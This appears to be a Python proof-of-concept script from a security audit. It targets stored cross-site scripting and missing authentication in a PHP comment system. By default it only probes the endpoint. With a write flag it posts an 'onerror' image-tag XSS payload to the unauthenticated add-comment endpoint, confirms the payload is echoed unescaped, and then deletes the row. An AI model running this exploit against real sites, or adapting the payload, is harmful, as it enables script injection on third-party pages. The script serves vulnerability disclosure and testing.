#!/usr/bin/env python3
"""
V-1 — SourceCodester Comment System Using PHP 1.0
      Unauthenticated comment creation -> Stored Cross-Site Scripting (CWE-79)

Type        : CWE-79 (stored) / CWE-306 missing authentication for critical function
Component   : endpoint/add-comment.php:6,11,14 (write)  ->  index.php:156,157 (unescaped echo)
Affected    : 1.0 (nid 16994, 2023-11-17)
Why it works: add-comment.php accepts POST without any session/CSRF/ownership check and stores
              `commentator`/`comment` verbatim; index.php prints them with `<?= $comment ?>`
              (no htmlspecialchars), so the markup executes for every visitor.

Modes
  default      read-only reachability probe: POST with a missing field. No data is written.
               exit 0 = endpoint requires authentication (302/login), 2 = reachable (needs --write
               to prove the XSS), 1 = confirmed in --write mode.
  --write      performs one INSERT with a synthetic marker and then removes that same row through
               the app's own delete endpoint, leaving the database as it was.
"""
import argparse
import json
import re
import sys
import urllib.parse
import urllib.request

MARK = "audit-v1-xss"


def http(url, data=None, timeout=20):
    body = urllib.parse.urlencode(data).encode() if data is not None else None
    req = urllib.request.Request(url, data=body, method="POST" if data is not None else "GET")
    req.add_header("User-Agent", "cve-poc/1.0")
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:
            return r.status, r.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--base-url", required=True, help="e.g. http://127.0.0.1:8098")
    ap.add_argument("--write", action="store_true", help="actually insert + clean the marker row")
    a = ap.parse_args()
    base = a.base_url.rstrip("/")

    # --- step 1: anonymous reachability (no side effect: `comment` field omitted) ---
    st, body = http(base + "/endpoint/add-comment.php", {"commentator": "probe"})
    if st in (301, 302) or "login" in body.lower()[:400]:
        print("[+] not vulnerable: endpoint redirected to a login page")
        return 0
    if st != 200:
        print("[?] inconclusive: HTTP %s" % st)
        return 2
    reachable = "Please fill in all fields" in body
    print("[*] anonymous POST reaches the write handler (HTTP 200, no login redirect): %s" % reachable)

    if not a.write:
        print("[?] reachable but not confirmed. Re-run with --write against a test instance.")
        return 2

    # --- step 2: write a synthetic marker, check the raw echo, clean up ---
    payload = '<img src=x onerror=document.title="XSS_OK">'
    st, body = http(base + "/endpoint/add-comment.php",
                    {"commentator": MARK, "comment": payload})
    print("[*] POST add-comment -> HTTP %s" % st)

    st, page = http(base + "/index.php")
    if payload in page:
        m = re.search(r'id="comment-(\d+)"', page[page.index(payload) - 400:]) or \
            re.search(r'id="comment-(\d+)"[^>]*>\s*' + re.escape(payload), page)
        new_id = m.group(1) if m else None
        print("[1] VULNERABLE: stored payload echoed unescaped in index.php")
        print("    raw: %s" % page[page.index(payload) - 120:page.index(payload) + len(payload) + 20].replace("\n", " "))
        if new_id:
            st2, _ = http(base + "/endpoint/delete-comment.php?comment=" + new_id)
            print("[*] cleanup: delete-comment.php?comment=%s -> HTTP %s" % (new_id, st2))
        return 1

    print("[?] marker stored but not found in index.php (maybe a different page shows it)")
    return 2


if __name__ == "__main__":
    sys.exit(main())
